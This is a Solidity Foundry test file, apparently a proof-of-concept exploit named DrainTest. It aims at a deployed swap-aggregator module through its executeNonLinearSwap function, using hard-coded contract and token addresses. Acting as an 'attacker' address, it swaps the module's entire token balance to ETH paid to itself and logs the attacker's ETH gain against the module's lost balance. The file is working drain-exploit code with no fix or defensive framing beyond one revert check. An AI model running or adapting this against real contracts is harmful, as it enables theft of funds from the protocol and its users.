// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.25;
import {Test} from "forge-std/Test.sol";
interface IERC20 { function balanceOf(address) external view returns(uint256); }
interface IMod {
  struct S { address srcToken; address dstToken; address pairAddr; uint256 percentage; uint fee; uint feeSrc; uint feeDst; uint liquidityType; bytes data; }
  struct R { uint256 srcAmount; uint256 dstMinAmount; uint isFromNative; uint isToNative; S[] paths; }
  function executeNonLinearSwap(uint256,uint256,R calldata,address,uint256,address) external payable returns(uint256,address);
}
contract DrainTest is Test {
  IMod constant MOD = IMod(0xAE3FBA9dbc5226A23e4E95EE2C729143d3dB5c6e);
  address constant PM = 0x8366a39CC670B4001A1121B8F6A443A643e40951;
  address constant WETH = 0x0Bd7D308f8E1639FAb988df18A8011f41EAcAD73;
  address constant T0 = 0xeC90adc7157d68d9213a88627b66956950374a3e;
  address constant PONS = 0x39dBED3a2bd333467115dE45665cC57F813C4571;
  address attacker = address(0x000000000000000000000000000000000000a11c);
  receive() external payable {}
  function run(address tok, uint24 fee, int24 spacing) internal returns(uint256) {
    uint256 b = IERC20(tok).balanceOf(address(MOD));
    emit log_named_address("token",tok);
    emit log_named_uint("module_token_bal_before",b);
    IMod.S[] memory p = new IMod.S[](1);
    p[0] = IMod.S({srcToken:tok,dstToken:WETH,pairAddr:PM,percentage:1_000_000,fee:fee,feeSrc:10_000,feeDst:10_000,liquidityType:24,data:abi.encode(spacing,address(0),address(0),tok)});
    IMod.R memory r = IMod.R({srcAmount:b,dstMinAmount:0,isFromNative:0,isToNative:1,paths:p});
    uint256 e0 = attacker.balance;
    vm.prank(attacker);
    uint256 g0 = gasleft();
    (uint256 out,address t) = MOD.executeNonLinearSwap(0,0,r,attacker,type(uint256).max,address(0));
    uint256 used = g0 - gasleft();
    require(t == WETH, "tok");
    emit log_named_uint("out",out);
    emit log_named_uint("attacker_eth_delta",attacker.balance-e0);
    emit log_named_uint("module_token_bal_after",IERC20(tok).balanceOf(address(MOD)));
    emit log_named_uint("gas_used_call",used);
    return out;
  }
  function test_main_fresh_pin() public { run(T0,900000,9000); }
  function test_pons_fresh_pin() public { run(PONS,10204,204); }
  function test_negative_zero_src_reverts() public {
    IMod.S[] memory p = new IMod.S[](1);
    p[0] = IMod.S({srcToken:T0,dstToken:WETH,pairAddr:PM,percentage:1_000_000,fee:900000,feeSrc:10_000,feeDst:10_000,liquidityType:24,data:abi.encode(int24(9000),address(0),address(0),T0)});
    IMod.R memory r = IMod.R({srcAmount:0,dstMinAmount:0,isFromNative:0,isToNative:1,paths:p});
    vm.prank(attacker);
    (bool ok,) = address(MOD).call(abi.encodeWithSelector(IMod.executeNonLinearSwap.selector,uint256(0),uint256(0),r,attacker,type(uint256).max,address(0)));
    require(!ok, "zero src should revert");
    emit log_named_string("zero_src_result", "reverted as expected");
  }
}
